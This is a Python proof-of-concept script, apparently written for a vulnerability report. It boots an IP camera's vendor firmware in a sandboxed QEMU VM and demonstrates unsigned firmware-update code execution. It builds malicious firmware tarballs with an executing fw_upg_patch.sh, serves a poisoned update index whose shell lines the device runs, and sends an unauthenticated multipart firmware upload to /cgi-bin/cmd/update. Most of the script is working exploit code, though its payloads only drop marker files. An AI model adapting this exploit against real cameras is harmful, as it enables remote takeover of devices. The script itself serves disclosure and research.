#!/usr/bin/env python3
"""B13-20 PoC: boot the vendor 6.17.02 rootfs in qemu-system-arm (QEMU virt + Debian 6.1 armmp kernel,
TCG) and run the firmware-update PoC against the vendor's unmodified update scripts.

usage: run_vm_poc.py <report_dir> <out_dir>
- one VM at a time; QEMU user network with restrict=on: the guest cannot reach the host or the
  Internet. The only inbound path is 127.0.0.1:<port> -> guest TCP 80 (vendor httpd). The only
  "Internet" peer is a stand-in HTTP server on the host (127.0.0.1), wired through QEMU guestfwd as
  10.0.2.100:80 (index) and 10.0.2.101:8080 (image): it plays the on-path attacker answering the camera's
  plaintext-HTTP download requests.
- serial console commands are kept short (tty line limit); results are tee'd to /tmp inside the guest.
- timeline: vendor rcS -> phase 1 (web-upload updater invocation) -> phase 2 (auto-upgrade chain)
  -> wait for the firmware's own aistreamer_monitor to enter safe mode -> HTTP entry probes.
"""
import hashlib, http.server, io, re, shlex, signal, socket, subprocess as sp, sys, tarfile, threading, time
from pathlib import Path

rd = Path(sys.argv[1]).resolve()
out = Path(sys.argv[2]).resolve()
out.mkdir(parents=True, exist_ok=True)
W = rd / '_work'
K = Path.home() / 'datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp'
DEADLINE = 330
MARK = 'PWNED_HTTP_UPLOAD'


def evil_tgz(image_text, marker):
    buf = io.BytesIO()
    image = image_text.encode()
    payload = ("#!/bin/sh\n"
               "echo \"[PAYLOAD] fw_upg_patch.sh from the attacker package is executing: uid=$(id -u) euid=$(id -u)\"\n"
               "echo \"[PAYLOAD] started by parent pid $PPID: $(tr '\\0' ' ' < /proc/$PPID/cmdline)\"\n"
               f"echo owned > /var/run/{marker}\n").encode()

    def add(name, blob, mode=0o644):
        ti = tarfile.TarInfo(name)
        ti.size, ti.mode, ti.mtime = len(blob), mode, 1610000000
        ti.uid = ti.gid = 0
        tf.addfile(ti, io.BytesIO(blob))
    with tarfile.open(fileobj=buf, mode='w:gz') as tf:
        add('bootpImage.ub', image)
        add('version.conf', b"FIRMWARE_VERSION='A1D-500-V6.00.00-PWN'\n")
        d = tarfile.TarInfo('fw_upg_patch'); d.type = tarfile.DIRTYPE; d.mode = 0o775; d.mtime = 1610000000
        tf.addfile(d)
        add('fw_upg_patch/fw_upg_patch.sh', payload, 0o755)
    return buf.getvalue()


PKG = evil_tgz('ATTACKER-CONTROLLED bootpImage.ub - delivered by the poisoned download server, no signature, no hash\n', 'PWNED_AUTO')
(out / 'poc_fw.upg').write_bytes(PKG)                       # image offered by the "attacker" server
UPKG = evil_tgz('ATTACKER-CONTROLLED bootpImage.ub - uploaded through HTTP, no signature, no hash\n', MARK)


def multipart(pkg, field=b'URL_FIRMWARE_IMAGE'):
    """browser-equivalent multipart body of the vendor form (WebUI/setup/setup_maintain_firmware-file_frame.html:
    <form name="FIRMWARE_FORM" method="POST" enctype="multipart/form-data"> <input type="FILE" name="URL_FIRMWARE_IMAGE">)"""
    bd = b'----PoCBoundaryB1320'
    return (b'--' + bd + b'\r\nContent-Disposition: form-data; name="' + field + b'"; filename="poc_upload.tgz"'
            b'\r\nContent-Type: application/octet-stream\r\n\r\n' + pkg + b'\r\n--' + bd + b'--\r\n')


MODE = sys.argv[3] if len(sys.argv) > 3 else ''
if MODE.startswith('tgz:'):       # variant runs: same multipart envelope, different tar.gz payload file
    UPKG = multipart(open(MODE[4:], 'rb').read())
else:
    UPKG = multipart(UPKG)            # browser-equivalent multipart body, form field URL_FIRMWARE_IMAGE
INDEX = ("HREF='http://10.0.2.101:8080/'\n"
         "A1_FW_VER='V6.99.99'\n"
         "A1_FW_URL='poc_fw.upg'\n"
         "A1_FW_LOG='none'\n"
         "# lines below are plain shell: auto_check_new_fw dot-sources whatever HTTP delivers\n"
         "echo \"[PAYLOAD] shell lines inside the index fetched over HTTP executed: uid=$(id -u)\"\n"
         "echo owned > /var/run/PWNED_INDEX\n").encode()
(out / 'poc_index.txt').write_bytes(INDEX)
srv_log = (out / 'http_server.log').open('w')
lock = threading.Lock()


def slog(*a):
    with lock:
        srv_log.write(time.strftime('%FT%T') + ' ' + ' '.join(str(x) for x in a) + '\n')
        srv_log.flush()


class StandIn(http.server.BaseHTTPRequestHandler):
    """The attacker's / poisoned download server. Serves the index on 10.0.2.100 and the image on 10.0.2.101."""
    protocol_version = 'HTTP/1.1'

    def log_message(self, *a):
        pass

    def do_GET(self):
        body = INDEX if self.path.endswith('poc_index.txt') else PKG
        slog(f'{self.server.role}: {self.command} {self.path} {self.request_version}',
             '| User-Agent:', self.headers.get('User-Agent'), '| Host:', self.headers.get('Host'),
             f'-> 200 OK, {len(body)} bytes, sha256', hashlib.sha256(body).hexdigest())
        self.send_response(200)
        self.send_header('Content-Type', 'application/octet-stream')
        self.send_header('Content-Length', str(len(body)))
        self.send_header('Connection', 'keep-alive')
        self.end_headers()
        self.wfile.write(body)
        self.wfile.flush()
        self.close_connection = False      # keep the chardev link up for a possible next request


servers = []
for role in ('index', 'image'):
    srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), StandIn)
    srv.role = role
    srv.daemon_threads = True
    servers.append(srv)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    slog(f'stand-in HTTP server role={role} listening on 127.0.0.1:{srv.server_address[1]}')

with socket.socket() as s:
    s.bind(('127.0.0.1', 0))
    hp = s.getsockname()[1]
cmd = ['qemu-system-arm', '-M', 'virt,highmem=off', '-accel', 'tcg', '-cpu', 'cortex-a15', '-m', '512M', '-smp', '1',
       '-display', 'none', '-monitor', 'none', '-serial', 'stdio', '-no-reboot',
       '-kernel', str(K), '-initrd', str(W / 'poc.cpio.gz'),
       '-append', 'console=ttyAMA0,115200 rdinit=/init panic=-1 loglevel=4',
       '-netdev', (f'user,id=n0,restrict=on,net=10.0.2.0/24,dhcpstart=10.0.2.15,'
                   f'hostfwd=tcp:127.0.0.1:{hp}-10.0.2.15:80,'
                   f'guestfwd=tcp:10.0.2.100:80-tcp:127.0.0.1:{servers[0].server_address[1]},'
                   f'guestfwd=tcp:10.0.2.101:8080-tcp:127.0.0.1:{servers[1].server_address[1]}'),
       '-device', 'virtio-net-device,netdev=n0']
(out / 'qemu.cmd').write_text(shlex.join(cmd) + '\n')
(out / 'host_port').write_text(str(hp) + '\n')
(out / 'http_probes.txt').write_bytes(b'')
runlog = (out / 'run.log').open('w')
start = time.monotonic()


def log(*a):
    line = f'{time.strftime("%FT%T%z")} {time.monotonic() - start:7.2f} ' + ' '.join(str(x) for x in a)
    runlog.write(line + '\n')
    runlog.flush()
    print(line, flush=True)


def stop(*a):
    raise SystemExit(128 + a[0])


for sig in (signal.SIGHUP, signal.SIGTERM):
    signal.signal(sig, stop)


def curl(label, method, path, headers=(), body_file=None, creds=None, quick=False, slow=False):
    args = ['curl', '-q', '--noproxy', '*', '--connect-timeout', '1' if quick else '2',
            '--max-time', '3' if quick else ('14' if slow else '8'), '--http1.1', '-i', '-sS', '-H', 'Connection: close',
            f'http://127.0.0.1:{hp}{path}']
    if method == 'POST':
        args += ['-X', 'POST']
    for h in headers:
        args += ['-H', h]
    if creds is not None:
        args += ['-H', f'Authorization: Basic {creds}']
    if body_file:
        args += ['--data-binary', '@' + str(body_file)]
    ret = sp.run(args, capture_output=True)
    (out / f'{label}.http').write_bytes(ret.stdout)
    (out / f'{label}.stderr').write_bytes(ret.stderr)
    with (out / 'http_probes.txt').open('ab') as f:
        shown = [a if not a.startswith('Basic ') else 'Basic <redacted-in-log>' for a in args]
        f.write((f'\n--- {label} t={time.monotonic() - start:.2f}s ---\n$ ' + shlex.join(shown) + '\n').encode())
        f.write(ret.stdout)
        f.write(ret.stderr)
        f.write(f'\n[curl exit {ret.returncode}]\n'.encode())
    m = re.match(rb'HTTP/\d\.\d (\d+)', ret.stdout)
    status = m.group(1).decode() if m else None
    log('http', label, 'curl_exit', ret.returncode, 'status', status, 'bytes', len(ret.stdout))
    return ret.returncode, status, ret.stdout


clog = out / 'console.log'
with clog.open('wb') as serial, runlog:
    log('qemu', 'host_port', hp, 'firmware A1D-500-V6.17.02-AC', 'kernel', K.name)
    vm = sp.Popen(cmd, stdin=sp.PIPE, stdout=serial, stderr=sp.STDOUT)

    def send(s):
        if vm.poll() is None:
            log('serial:', s)
            vm.stdin.write((s + '\n').encode())
            vm.stdin.flush()

    def wait_for(pattern, timeout):
        frm = len(clog.read_bytes())
        until = min(time.monotonic() + timeout, start + DEADLINE)
        while time.monotonic() < until:
            if vm.poll() is not None:
                return None
            m = re.search(pattern, clog.read_bytes()[frm:])
            if m:
                return m
            time.sleep(0.2)
        return None

    def idle(t):
        until = min(time.monotonic() + t, start + DEADLINE)
        while time.monotonic() < until and vm.poll() is None:
            time.sleep(0.2)

    def phase(n, *args):
        # the typed marker text differs from the printed one, so only real output matches
        send(f'/lab/poc/phase{n}.sh {" ".join(args)} > /tmp/poc_phase{n}.log 2>&1; echo PHASE{n}-RC=$?-OK')
        m = wait_for(rb'PHASE%d-RC=(\d)-OK' % n, 75)
        log(f'phase{n} exit', m.group(1).decode() if m else 'TIMEOUT')
        send(f'cat /tmp/poc_phase{n}.log; echo CAT-P""HASE{n}-END')
        m = wait_for(rb'\r?\nCAT-PHASE%d-END\r?\n' % n, 60)
        log(f'phase{n} log dump', 'complete' if m else 'TIMEOUT')

    try:
        # 1. wait for the vendor rcS to finish (its last step prints "Start Dropbear") and the serial shell
        m = wait_for(rb'Start Dropbear', 80)
        log('vendor rcS finished (Start Dropbear)', 'seen' if m else 'TIMEOUT')
        idle(3)
        for _ in range(6):
            send('echo LAB-READ""Y-$((6*7)); cat /etc/default/firmware_version_orig.conf')
            m = wait_for(rb"LAB-READY-42\r?\nFIRMWARE_VERSION='A1D-500-V6\.17\.02-AC'", 8)
            if m:
                break
            idle(3)
        log('serial shell ready, running firmware', bool(m))
        if not m:
            raise SystemExit('no serial shell')

        # 2. phase 1: vendor /etc/init.d/firmware with attacker packages (web-upload invocation)
        phase(1)
        # 3. phase 2: auto-upgrade chain (auto_check_new_fw -> fw_auto_upgrade -> firmware save 1)
        phase(2, 'http://10.0.2.100/poc_index.txt')

        # 4. wait for the firmware's own monitor to put aistreamer into safe mode, then HTTP entry probes.
        #    The vendor ERROR_LOOP reboots the camera ~31 s after entering safe mode, so stay quick.
        m = wait_for(rb'enter safe mode', 230)
        log('aistreamer_monitor: enter safe mode', 'seen' if m else 'TIMEOUT')
        ok = False
        while time.monotonic() - start < 285 and vm.poll() is None:
            rc, st, _ = curl('poll_root', 'GET', '/', quick=True)
            if rc == 0:
                ok = True
                break
            idle(0.5)
        log('vendor httpd (aistreamer ERROR_LOOP) answers', ok)
        curl('root_safemode', 'GET', '/')
        curl('login_default', 'GET', '/cgi-bin/system?USER=admin&PWD=&LOGIN&SYSTEM_INFO')
        curl('login_wrongpw', 'GET', '/cgi-bin/system?USER=admin&PWD=not-the-password&LOGIN&SYSTEM_INFO')
        curl('info_nocreds', 'GET', '/cgi-bin/system?SYSTEM_INFO')

        def sh(cmd, tag):                      # short serial commands; marker text differs from what is typed
            send(cmd + f'; echo {tag}-D$((1))NE')
            return wait_for(rb'\r?\n' + tag.encode() + rb'-D1NE\r?\n', 12) is not None

        log('serial: aistreamer PATH', sh('tr "\\0" "\\n" < /proc/$(pidof aistreamer)/environ | grep ^PATH', 'PATH'))
        log('serial: clean markers', sh('rm -f /var/run/PWNED_* /var/run/Fail /var/run/fw_status /tmp/poc_nand/*', 'CLEAN1'))
        log('serial: clean staging dir', sh('rm -f /tmp/download.tgz /tmp/new_fw.bin; ls /tmp > /tmp/before.lst', 'CLEAN2'))
        if MODE == 'wrong-field-first':      # control: same body, but a form field aistreamer does not look for
            (out / 'upload_body_wrongfield.bin').write_bytes(multipart(b'', b'file'))     # empty part
            curl('upload_nocreds_wrongfield', 'POST', '/cgi-bin/cmd/update?FIRMWARE_SAVE',
                 ['Content-Type: multipart/form-data; boundary=----PoCBoundaryB1320'], out / 'upload_body_wrongfield.bin')
        (out / 'upload_body.bin').write_bytes(UPKG)
        curl('upload_nocreds', 'POST', '/cgi-bin/cmd/update?FIRMWARE_SAVE',
             ['Content-Type: multipart/form-data; boundary=----PoCBoundaryB1320'], out / 'upload_body.bin', slow=True)
        log('serial: state after upload', sh('ls -l /tmp/download.tgz /var/run/PWNED_* /var/run/Fail /tmp/poc_nand', 'STATE1'))
        log('serial: newest files in /tmp', sh('ls -lt /tmp | head -7', 'STATE2'))
        log('serial: newest files in /var/run', sh('ls -lt /var/run | head -6', 'STATE3'))
        log('serial: bytes captured from nandwrite', sh('cat /tmp/poc_nand/* 2>/dev/null | head -4', 'STATE4'))
        idle(1)
    finally:
        for srv in servers:
            srv.shutdown()
        srv_log.close()
        if vm.poll() is None:
            vm.terminate()
            try:
                vm.wait(timeout=5)
            except sp.TimeoutExpired:
                vm.kill()
                vm.wait()
        log('qemu exit', vm.returncode)
        s = sp.run(['pgrep', '-a', 'qemu-system'], stdout=sp.PIPE)
        lines = [b' '.join(l.split()[:2]) for b_l in [s.stdout] for l in b_l.splitlines()]
        (out / 'after-qemu.txt').write_bytes(b'\n'.join(lines) + b'\n')
        log('pgrep -a qemu-system after run (pid + program):', [l.decode() for l in lines])
